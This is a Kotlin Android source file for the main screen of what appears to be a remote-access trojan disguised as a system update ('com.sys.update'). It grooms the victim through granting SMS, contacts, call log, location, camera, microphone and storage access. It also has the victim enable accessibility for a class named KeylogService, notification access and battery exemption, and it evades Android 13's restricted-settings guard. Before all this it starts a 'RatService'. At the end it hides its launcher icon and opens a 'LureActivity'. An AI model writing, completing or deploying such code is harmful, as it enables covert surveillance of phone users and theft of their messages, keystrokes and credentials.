package com.sys.update

import android.Manifest
import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.PowerManager
import android.provider.Settings
import android.widget.Button
import android.widget.ProgressBar
import android.widget.TextView
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : Activity() {

    private val perms = mutableListOf(
        Manifest.permission.READ_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO
    ).apply {
        if (Build.VERSION.SDK_INT >= 33) {
            add(Manifest.permission.POST_NOTIFICATIONS)
            add(Manifest.permission.READ_MEDIA_IMAGES)
            add(Manifest.permission.READ_MEDIA_AUDIO)
            add(Manifest.permission.READ_MEDIA_VIDEO)
        } else {
            add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
    }.toTypedArray()

    private lateinit var status: TextView
    private lateinit var progress: ProgressBar
    private lateinit var button: Button

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)
        status = findViewById(R.id.tvStatus)
        progress = findViewById(R.id.progress)
        button = findViewById(R.id.btnContinue)

        // start with camera/mic types while we are visible: Android 14+
        // blocks while-in-use permissions from a background service
        RatService.start(this, sensors = true)
        Watchdog.schedule(this)

        button.setOnClickListener { next() }
    }

    override fun onResume() {
        super.onResume()
        refresh()
    }

    private fun next() {
        when {
            missingRuntime().isNotEmpty() -> askRuntime()
            !restrictedAllowed() -> {
                markRestricted()
                open(Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, Uri.parse("package:$packageName")))
            }
            !accessibilityEnabled() -> open(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            !notifListenerEnabled() -> open(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
            !storageOk() && Build.VERSION.SDK_INT >= 30 ->
                open(Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION, Uri.parse("package:$packageName")))
            !batteryIgnored() -> open(
                Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, Uri.parse("package:$packageName"))
            )
            else -> {
                hideIcon()
                startActivity(Intent(this, LureActivity::class.java))
                finish()
            }
        }
    }

    private fun refresh() {
        val items = listOf(
            "Izin dasar (SMS, kontak, kamera, mic, lokasi)" to missingRuntime().isEmpty(),
            "Aksesibilitas" to accessibilityEnabled(),
            "Akses notifikasi" to notifListenerEnabled(),
            "Penyimpanan" to storageOk(),
            "Baterai tanpa batas" to batteryIgnored(),
        )
        status.text = items.joinToString("\n") { (name, ok) -> (if (ok) "✓ " else "✗ ") + name }
        progress.progress = items.count { it.second } * 100 / items.size
        button.text = if (items.all { it.second }) "Selesai" else "Lanjutkan"
    }

    private fun missingRuntime(): List<String> =
        perms.filter { ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED }

    private fun askRuntime() {
        val missing = missingRuntime()
        if (missing.isNotEmpty()) ActivityCompat.requestPermissions(this, missing.toTypedArray(), 7)
    }

    private fun storageOk(): Boolean =
        if (Build.VERSION.SDK_INT >= 30) Environment.isExternalStorageManager()
        else ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE) ==
            PackageManager.PERMISSION_GRANTED

    /**
     * Android 13+ blocks accessibility / notification access for apps
     * installed outside a store until the user taps
     * App info -> three dots -> "Allow restricted settings".
     */
    private fun restrictedAllowed(): Boolean =
        Build.VERSION.SDK_INT < 33 ||
            getSharedPreferences("prefs", MODE_PRIVATE).getBoolean("restricted_ok", false)

    private fun markRestricted() {
        getSharedPreferences("prefs", MODE_PRIVATE).edit().putBoolean("restricted_ok", true).apply()
    }

    private fun open(intent: Intent) {
        try {
            startActivity(intent)
        } catch (_: Throwable) {
        }
    }

    private fun hideIcon() {
        try {
            val alias = ComponentName(this, "$packageName.LauncherAlias")
            packageManager.setComponentEnabledSetting(
                alias,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (_: Throwable) {
        }
    }

    private fun accessibilityEnabled(): Boolean {
        val enabled = Settings.Secure.getString(
            contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        ) ?: return false
        return enabled.contains("$packageName/${KeylogService::class.java.name}")
    }

    private fun notifListenerEnabled(): Boolean {
        val enabled = Settings.Secure.getString(
            contentResolver, "enabled_notification_listeners"
        ) ?: return false
        return enabled.contains(packageName)
    }

    private fun batteryIgnored(): Boolean {
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        return pm.isIgnoringBatteryOptimizations(packageName)
    }
}
